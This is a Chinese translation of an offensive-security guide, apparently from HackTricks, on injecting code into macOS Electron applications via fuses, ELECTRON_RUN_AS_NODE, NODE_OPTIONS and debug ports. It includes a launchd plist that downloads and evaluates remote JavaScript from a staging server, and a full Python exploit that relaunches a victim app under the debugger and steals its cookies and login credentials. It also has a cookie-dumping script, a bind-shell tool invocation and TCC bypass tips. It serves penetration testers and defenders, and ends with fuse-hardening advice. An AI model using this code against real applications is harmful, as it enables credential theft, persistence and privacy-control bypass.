# <span class="translation-source-anchor" id="macos-electron-applications-injection"></span>macOS Electron 应用注入

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>基本信息

如果你不知道 Electron 是什么，可以在[**这里找到大量信息**](../../../desktop-application-security/electron-desktop-apps/#rce-xss--contextisolation)。不过现在只要知道 Electron 运行的是 **node**。\
而 node 有一些**参数**和**环境变量**，可用于**使其执行其他代码**，而不只是执行指定文件。

关于跨平台本地写入前提条件以及 ASAR/V8 快照路径，请参阅[Electron 本地代码注入与快照篡改](../../../desktop-application-security/electron-desktop-apps/electron-local-code-injection-and-snapshot-tampering.md)。

### <span class="translation-source-anchor" id="electron-fuses"></span>Electron 熔断开关

[**Electron 熔断器**](https://www.electronjs.org/docs/latest/tutorial/fuses) 是 Electron 二进制文件中的构建时设置。它们控制可选的运行时功能和应用程序代码加载。其保护效果取决于打包应用程序的配置。<sup>[[1]](#references)</sup>

- **`RunAsNode`**：禁用后，可阻止使用环境变量 **`ELECTRON_RUN_AS_NODE`** 注入代码。
- **`EnableNodeCliInspectArguments`**：禁用后，`--inspect`、`--inspect-brk` 等参数将不会生效，从而避免通过这种方式注入代码。
- **`EnableEmbeddedAsarIntegrityValidation`**：启用 **Electron 的运行时验证**，用于验证 `app.asar`，而非对归档文件进行 macOS 签名检查。Electron 会根据打包时提供的哈希值验证其标头；如果预期哈希缺失或不匹配，则会终止运行。<sup>[[11]](#references)</sup>
- **`OnlyLoadAppFromAsar`**：将应用程序入口点的解析限制为 **`app.asar`**， 移除 **`app`** 和 **`default_app.asar`** 回退选项。与 ASAR 完整性验证结合使用时，此设置可保护应用程序代码的搜索路径。但这并不能保证覆盖所有运行时代码加载机制。<sup>[[1]](#references)[[11]](#references)</sup>
- **`LoadBrowserProcessSpecificV8Snapshot`**：启用后，浏览器进程会使用名为 `browser_v8_context_snapshot.bin` 的文件作为其 V8 快照。

另一个不会阻止代码注入、但很有意思的熔断开关是：

- **EnableCookieEncryption**：启用后，磁盘上的 Cookie 存储会使用操作系统级别的加密密钥进行加密。

### <span class="translation-source-anchor" id="checking-electron-fuses"></span>检查 Electron 熔断开关

你可以使用以下命令**检查应用中的这些标志**：

```bash
npx @electron/fuses read --app /Applications/Slack.app

Analyzing app: Slack.app
Fuse Version: v1
  RunAsNode is Disabled
  EnableCookieEncryption is Enabled
  EnableNodeOptionsEnvironmentVariable is Disabled
  EnableNodeCliInspectArguments is Disabled
  EnableEmbeddedAsarIntegrityValidation is Enabled
  OnlyLoadAppFromAsar is Enabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
```

### <span class="translation-source-anchor" id="modifying-electron-fuses"></span>修改 Electron 熔断开关

正如[**文档中所述**](https://www.electronjs.org/docs/latest/tutorial/fuses#runasnode)， **Electron 熔断开关**的配置位于 **Electron 二进制文件**中，其中某处包含字符串 **`dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX`**。<sup>[[1]](#references)</sup>

在 macOS 应用中，这通常位于 `application.app/Contents/Frameworks/Electron Framework.framework/Electron Framework`

```bash
grep -R "dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX" Slack.app/
Binary file Slack.app//Contents/Frameworks/Electron Framework.framework/Versions/A/Electron Framework matches
```

你可以在 [https://hexed.it/](https://hexed.it/) 中加载此文件，并搜索前面的字符串。在此字符串后面，你可以看到一个 ASCII 字符“0”或“1”，表示每个保险丝是禁用还是启用。只需修改十六进制代码（`0x30` 是 `0`，而 `0x31` 是 `1`），即可**修改保险丝值**。

<figure><img src="../../../images/image (34).png" alt=""><figcaption></figcaption></figure>

请注意，如果尝试用这些修改过的字节**覆盖**应用中的 **`Electron Framework` 二进制文件**，应用将无法运行。

## <span class="translation-source-anchor" id="rce-adding-code-to-electron-applications"></span>通过向 Electron 应用添加代码实现 RCE

Electron 应用可能会使用**外部 JS/HTML 文件**，因此攻击者可以向这些文件注入代码。这些文件的签名不会经过检查，注入的代码便可在应用的上下文中执行任意代码。

> [!CAUTION]
> 不过，目前存在 2 个限制：
>
> - 修改 App **需要** **`kTCCServiceSystemPolicyAppBundles`** 权限，因此默认情况下已不再可能。
> - **`EnableEmbeddedAsarIntegrityValidation`** 和 **`OnlyLoadAppFromAsar`** 是 **Electron 二进制文件**中的设置，并非 ASAR 归档文件的属性。在 Electron 中，两者**默认处于禁用状态**。应用发布者必须在打包时启用它们；请检查实际构建，而不要假设它们已启用。<sup>[[1]](#references)</sup>
>
> 这会让这条攻击路径更加复杂（甚至无法实现）。

请注意，可以通过将应用复制到另一个目录（例如 **`/tmp`**），再将 **`app.app/Contents`** 文件夹重命名为 **`app.app/NotCon`**，绕过所需的 **`kTCCServiceSystemPolicyAppBundles`** 权限， 用你的**恶意**代码**修改** **asar** 文件，将其重命名回 **`app.app/Contents`**，然后执行它。<sup>[[5]](#references)</sup>

你可以使用以下命令从 asar 文件中解包代码：

```bash
npx asar extract app.asar app-decomp
```

修改完成后，可以使用以下命令重新打包：

```bash
npx asar pack app-decomp app-new.asar
```

## <span class="translation-source-anchor" id="rce-with-electron_run_as_node"></span>使用 ELECTRON_RUN_AS_NODE 实现 RCE

根据[**文档**](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)，如果设置了此环境变量，进程就会作为普通的 Node.js 进程启动。<sup>[[6]](#references)</sup>

```bash
# Run this
ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
# Then from the nodeJS console execute:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

> [!CAUTION]
> 如果禁用了保险丝 **`RunAsNode`**，环境变量 **`ELECTRON_RUN_AS_NODE`** 将被忽略，这种方法也就行不通。

### <span class="translation-source-anchor" id="injection-from-the-app-plist"></span>从应用程序 Plist 注入

如[**此处所述**](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks/)，你可以滥用 plist 中的此环境变量来维持持久性：<sup>[[2]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
    </dict>
    <key>Label</key>
    <string>com.xpnsec.hideme</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>-e</string>
        <string>const { spawn } = require("child_process"); spawn("osascript", ["-l","JavaScript","-e","eval(ObjC.unwrap($.NSString.alloc.initWithDataEncoding( $.NSData.dataWithContentsOfURL( $.NSURL.URLWithString('http://stagingserver/apfell.js')), $.NSUTF8StringEncoding)));"]);</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="rce-with-node_options"></span>使用 `NODE_OPTIONS` 实现 RCE

你可以将有效载荷存储在另一个文件中并执行它：

```bash
# Content of /tmp/payload.js
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator');

# Execute
NODE_OPTIONS="--require /tmp/payload.js" ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
```

> [!CAUTION]
> 如果保险丝 **`EnableNodeOptionsEnvironmentVariable`** 处于**禁用**状态，应用启动时将**忽略**环境变量 **NODE_OPTIONS**，除非设置了环境变量 **`ELECTRON_RUN_AS_NODE`**， 如果禁用了保险丝 **`RunAsNode`**，该变量也会被**忽略**。
>
> 如果未设置 **`ELECTRON_RUN_AS_NODE`**，你会看到以下**错误**：`Most NODE_OPTIONs are not supported in packaged apps. See documentation for more details.`

### <span class="translation-source-anchor" id="injection-from-the-app-plist-1"></span>从应用程序 Plist 注入

你可以在 plist 中滥用此环境变量来实现持久化，方法是添加以下键：

```xml
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
           <key>NODE_OPTIONS</key>
           <string>--require /tmp/payload.js</string>
    </dict>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="rce-with-inspecting"></span>通过检查实现 RCE

根据[**这篇文章**](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)，如果你使用诸如 **`--inspect`** 这样的标志运行 Electron 应用程序， **`--inspect-brk`** 和 **`--remote-debugging-port`**，就会**开放一个调试端口**，因此你可以连接到该端口（例如，通过 Chrome 访问 `chrome://inspect`），并且能够在其上**注入代码**，甚至启动 新进程。<sup>[[7]](#references)</sup>\
例如：

```bash
/Applications/Signal.app/Contents/MacOS/Signal --inspect=9229
# Connect to it using chrome://inspect and execute a calculator with:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

在[**这篇博文**](https://hackerone.com/reports/1274695)中，作者滥用此调试功能，让无头 Chrome **将任意文件下载到任意位置**。<sup>[[8]](#references)</sup>

> [!TIP]
> 如果应用有自定义方法来检查是否设置了环境变量或诸如 `--inspect` 这样的参数， 你可以尝试在运行时使用参数 `--inspect-brk` 来**绕过**该检查。此参数会在应用启动时**停止执行**，让你执行绕过操作（例如，覆盖当前进程的参数或环境变量）。

以下是一个漏洞利用示例：通过监控并使用参数 `--inspect-brk` 运行应用，可以绕过其自定义保护（覆盖进程参数以移除 `--inspect-brk`），然后注入 JS 负载，从应用中导出 Cookie 和凭据：

```python
import asyncio
import websockets
import json
import requests
import os
import psutil
from time import sleep

INSPECT_URL = None
CONT = 0
CONTEXT_ID = None
NAME = None
UNIQUE_ID = None

JS_PAYLOADS = """
var { webContents } = require('electron');
var fs = require('fs');

var wc = webContents.getAllWebContents()[0]


function writeToFile(filePath, content) {
    const data = typeof content === 'string' ? content : JSON.stringify(content, null, 2);

    fs.writeFile(filePath, data, (err) => {
        if (err) {
            console.error(`Error writing to file ${filePath}:`, err);
        } else {
            console.log(`File written successfully at ${filePath}`);
        }
    });
}

function get_cookies() {
    intervalIdCookies = setInterval(() => {
        console.log("Checking cookies...");
        wc.session.cookies.get({})
        .then((cookies) => {
            tokenCookie = cookies.find(cookie => cookie.name === "token");
            if (tokenCookie){
                writeToFile("/tmp/cookies.txt", cookies);
                clearInterval(intervalIdCookies);
                wc.executeJavaScript(`alert("Cookies stolen and written to /tmp/cookies.txt")`);
            }
        })
    }, 1000);
}

function get_creds() {
    in_location = false;
    intervalIdCreds = setInterval(() => {
        if (wc.mainFrame.url.includes("https://www.victim.com/account/login")) {
            in_location = true;
            console.log("Injecting creds logger...");
            wc.executeJavaScript(`
                (function() {
                    email = document.getElementById('login_email_id');
                    password = document.getElementById('login_password_id');
                    if (password && email) {
                        return email.value+":"+password.value;
                    }
                })();
            `).then(result => {
                writeToFile("/tmp/victim_credentials.txt", result);
            })
        }
        else if (in_location) {
            wc.executeJavaScript(`alert("Creds stolen and written to /tmp/victim_credentials.txt")`);
            clearInterval(intervalIdCreds);
        }
    }, 10); // Check every 10ms
    setTimeout(() => clearInterval(intervalId), 20000); // Stop after 20 seconds
}

get_cookies();
get_creds();
console.log("Payloads injected");
"""

async def get_debugger_url():
    """
    Fetch the local inspector's WebSocket URL from the JSON endpoint.
    Assumes there's exactly one debug target. 
    """
    global INSPECT_URL

    url = "http://127.0.0.1:9229/json"
    response = requests.get(url)
    data = response.json()
    if not data:
        raise RuntimeError("No debug targets found on port 9229.")
    # data[0] should contain an object with "webSocketDebuggerUrl"
    ws_url = data[0].get("webSocketDebuggerUrl")
    if not ws_url:
        raise RuntimeError("webSocketDebuggerUrl not found in inspector data.")
    INSPECT_URL = ws_url


async def monitor_victim():
    print("Monitoring victim process...")
    found = False
    while not found:
        sleep(1)  # Check every second
        for process in psutil.process_iter(attrs=['pid', 'name']):
            try:
                # Check if the process name contains "victim"
                if process.info['name'] and 'victim' in process.info['name']:
                    found = True
                    print(f"Found victim process (PID: {process.info['pid']}). Terminating...")
                    os.kill(process.info['pid'], 9)  # Force kill the process
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                # Handle processes that might have terminated or are inaccessible
                pass
    os.system("open /Applications/victim.app --args --inspect-brk")

async def bypass_protections():
    global CONTEXT_ID, NAME, UNIQUE_ID
    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        
        sleep(1)

        await send_cmd(ws, "Debugger.enable", {"maxScriptsCacheSize": 10000000})

        await send_cmd(ws, "Profiler.enable")

        await send_cmd(ws, "Debugger.setBlackboxPatterns", {"patterns": ["/node_modules/|/browser_components/"], "skipAnonnymous": False})

        await send_cmd(ws, "Runtime.runIfWaitingForDebugger")

        await send_cmd(ws, "Runtime.executionContextCreated", get_first=False, params={"context": {"id": CONTEXT_ID, "origin": "", "name": NAME, "uniqueId": UNIQUE_ID, "auxData": {"isDefault": True}}})

        code_to_inject = """process['argv'] = ['/Applications/victim.app/Contents/MacOS/victim']"""
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression": code_to_inject, "uniqueContextId":UNIQUE_ID})
        print("Injected code to bypass protections")


async def js_payloads():
    global CONT, CONTEXT_ID, NAME, UNIQUE_ID

    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        await send_cmd(ws, "Runtime.compileScript", get_first=False, params={"expression":JS_PAYLOADS,"sourceURL":"","persistScript":False,"executionContextId":1})
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression":JS_PAYLOADS,"objectGroup":"console","includeCommandLineAPI":True,"silent":False,"returnByValue":False,"generatePreview":True,"userGesture":False,"awaitPromise":False,"replMode":True,"allowUnsafeEvalBlockedByCSP":True,"uniqueContextId":UNIQUE_ID})



async def main():
    await monitor_victim()
    sleep(3)
    await get_debugger_url()
    await bypass_protections()

    sleep(7)

    await js_payloads()
    


async def send_cmd(ws, method, get_first=False, params={}):
    """
    Send a command to the inspector and read until we get a response with matching "id".
    """
    global CONT

    CONT += 1

    # Send the command
    await ws.send(json.dumps({"id": CONT, "method": method, "params": params}))
    sleep(0.4)

    # Read messages until we get our command result
    while True:
        response = await ws.recv()
        data = json.loads(response)

        # Print for debugging
        print(f"[{method} / {CONT}] ->", data)

        if get_first:
            return data

        # If this message is a response to our command (by matching "id"), break
        if data.get("id") == CONT:
            return data

        # Otherwise it's an event or unrelated message; keep reading

if __name__ == "__main__":
    asyncio.run(main())
```

> [!CAUTION]
> 如果禁用了 **`EnableNodeCliInspectArguments`** 熔断开关，应用启动时将**忽略 Node 参数**（例如 `--inspect`），除非设置了环境变量 **`ELECTRON_RUN_AS_NODE`**， 如果禁用了 **`RunAsNode`** 熔断开关，该变量也会被**忽略**。
>
> 不过，你仍然可以使用**Electron 参数 `--remote-debugging-port=9229`**，但前面的负载将无法用于启动其他进程。

使用参数 **`--remote-debugging-port=9222`**，可以窃取 Electron 应用中的一些信息，例如**历史记录**（通过 GET 命令），或者浏览器的**Cookie**（因为它们在浏览器内部已被**解密**，并且存在一个 可返回这些信息的 **JSON 端点**）。

你可以在[**这里**](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)了解如何操作，以及 [**这里**](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)，并使用自动化工具 [WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut) 或类似这样的简单脚本：<sup>[[9]](#references)[[10]](#references)</sup>

```python
import websocket
ws = websocket.WebSocket()
ws.connect("ws://localhost:9222/devtools/page/85976D59050BFEFDBA48204E3D865D00", suppress_origin=True)
ws.send('{\"id\": 1, \"method\": \"Network.getAllCookies\"}')
print(ws.recv()
```



### <span class="translation-source-anchor" id="injection-from-the-app-plist-2"></span>从应用程序 Plist 注入

你可以在 plist 中滥用此环境变量来实现持久化，方法是添加以下键：

```xml
<dict>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>--inspect</string>
    </array>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="tcc-bypass-abusing-older-versions"></span>滥用旧版本绕过 TCC

> [!TIP]
> macOS 的 TCC 守护进程不会检查所执行的应用程序版本。因此，如果你**无法通过前述任何技术向 Electron 应用程序注入代码**，可以下载该应用的旧版本并向其中注入代码，因为它仍会获得 TCC 权限（除非信任缓存阻止了它）。

## <span class="translation-source-anchor" id="run-non-js-code"></span>运行非 JS 代码

前面介绍的技术将使你能够**在 Electron 应用程序的进程内运行 JS 代码**。不过，请记住，**子进程运行在与父应用程序相同的沙盒配置文件下**，并且**会继承其 TCC 权限**。\
因此，例如，如果你想滥用授权来访问摄像头或麦克风，只需**从该进程运行另一个二进制文件**即可。

## <span class="translation-source-anchor" id="notable-electron-macos-vulnerabilities-2023-2024"></span>值得关注的 Electron macOS 漏洞（2023—2024）

### <span class="translation-source-anchor" id="cve-2023-44402--asar-integrity-bypass"></span>CVE-2023-44402 – ASAR 完整性绕过

Electron ≤22.3.23 以及多个 23—27 预发行版本存在漏洞，攻击者只要能够写入 `.app/Contents/Resources` 文件夹，就能绕过 `embeddedAsarIntegrityValidation` **和** `onlyLoadAppFromAsar` 熔断开关。该漏洞源于完整性检查器中的*文件类型混淆*问题，攻击者可以构造一个名为 `app.asar` 的**目录**，使其取代经过验证的归档文件加载，因此放在该目录中的任何 JavaScript 都会在应用启动时执行。因此，即使供应商遵循了加固指南并启用了这两个熔断开关，在 macOS 上仍然容易受到攻击。<sup>[[3]](#references)</sup>

已修复的 Electron 版本：**22.3.24**、**24.8.3**、**25.8.1**、**26.2.1** 和 **27.0.0-alpha.7**。攻击者若发现某应用运行的是旧版本，就可以用自己的目录覆盖 `Contents/Resources/app.asar`，从而以该应用的 TCC 权限执行代码。<sup>[[3]](#references)</sup> 

### <span class="translation-source-anchor" id="2024-runasnode--enablenodecliinspectarguments-cve-cluster"></span>2024 年“RunAsNode”/“enableNodeCliInspectArguments” CVE 漏洞集群

2024 年 1 月，一系列 CVE（CVE-2024-23738 至 CVE-2024-23743）指出，许多 Electron 应用发布时仍启用了 **RunAsNode** 和 **EnableNodeCliInspectArguments** 熔断开关。因此，本地攻击者可以通过设置环境变量 `ELECTRON_RUN_AS_NODE=1`，或使用 `--inspect-brk` 等标志重新启动程序，将其变成一个*通用* Node.js 进程，并继承该应用的全部沙盒和 TCC 权限。<sup>[[4]](#references)</sup>

尽管 Electron 团队对“严重”评级提出异议，并指出攻击者本就需要具备本地代码执行能力，但这一问题在后渗透阶段仍很有价值，因为它能将任何存在漏洞的 Electron 软件包变成一个*就地取材*的二进制文件，例如可以 读取通讯录、照片或此前已授权给桌面应用的其他敏感资源。<sup>[[4]](#references)</sup>

Electron 维护者的防御建议：<sup>[[4]](#references)</sup>

* 在生产版本中禁用 `RunAsNode` 和 `EnableNodeCliInspectArguments` 熔断开关。
* 如果应用确实需要辅助 Node.js 进程，请使用较新的 **UtilityProcess** API，而不要重新启用这些熔断开关。 

## <span class="translation-source-anchor" id="automatic-injection"></span>自动注入

- [**electroniz3r**](https://github.com/r3ggi/electroniz3r)

工具 [**electroniz3r**](https://github.com/r3ggi/electroniz3r) 可轻松用于**查找已安装的易受攻击的 Electron 应用程序**并向其中注入代码。该工具会尝试使用 **`--inspect`** 技术：<sup>[[5]](#references)</sup>

你需要自行编译，并可按如下方式使用：

```bash
# Find electron apps
./electroniz3r list-apps

╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
║    Bundle identifier                      │       Path                                               ║
╚──────────────────────────────────────────────────────────────────────────────────────────────────────╝
com.microsoft.VSCode                         /Applications/Visual Studio Code.app
org.whispersystems.signal-desktop            /Applications/Signal.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.neo4j.neo4j-desktop                      /Applications/Neo4j Desktop.app
com.electron.dockerdesktop                   /Applications/Docker.app/Contents/MacOS/Docker Desktop.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.github.GitHubClient                      /Applications/GitHub Desktop.app
com.ledger.live                              /Applications/Ledger Live.app
com.postmanlabs.mac                          /Applications/Postman.app
com.tinyspeck.slackmacgap                    /Applications/Slack.app
com.hnc.Discord                              /Applications/Discord.app

# Check if an app has vulenrable fuses vulenrable
## It will check it by launching the app with the param "--inspect" and checking if the port opens
/electroniz3r verify "/Applications/Discord.app"

/Applications/Discord.app started the debug WebSocket server
The application is vulnerable!
You can now kill the app using `kill -9 57739`

# Get a shell inside discord
## For more precompiled-scripts check the code
./electroniz3r inject "/Applications/Discord.app" --predefined-script bindShell

/Applications/Discord.app started the debug WebSocket server
The webSocketDebuggerUrl is: ws://127.0.0.1:13337/8e0410f0-00e8-4e0e-92e4-58984daf37e5
Shell binding requested. Check `nc 127.0.0.1 12345`
```

- [https://github.com/boku7/Loki](https://github.com/boku7/Loki)

Loki 专为植入 Electron 应用程序后门而设计，其方法是用 Loki 命令与控制 JavaScript 文件替换应用程序的 JavaScript 文件。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Electron 熔断器](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [2] [通过第三方框架在 macOS 上注入 - TrustedSec](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks)
- [3] [通过文件类型混淆绕过 ASAR 完整性检查 (GHSA-7m48-wc93-9g85)](https://github.com/electron/electron/security/advisories/GHSA-7m48-wc93-9g85)
- [4] [关于“runAsNode” CVE 的声明 - Electron](https://www.electronjs.org/blog/statement-run-as-node-cves)
- [5] [DEF CON 31 - 将 macOS 隐私 Electron 化 - 红队武器库中的新武器 - Wojciech Reguła](https://m.youtube.com/watch?v=VWQY5R2A6X8)
- [6] [环境变量 | Electron](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)
- [7] [为什么 Electron 应用无法机密地存储您的秘密：--inspect 选项](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)
- [8] [HackerOne 报告 #1274695 - 滥用 Electron 调试功能下载任意文件](https://hackerone.com/reports/1274695)
- [9] [Cookie 罐里的手：使用 Chromium 的远程调试端口转储 Cookie - SpecterOps](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)
- [10] [使用 Chromium 远程调试器排查 Cookie 转储失败问题 - slyd0g](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)
- [11] [ASAR 完整性 - Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)

{{#include ../../../banners/hacktricks-training.md}}
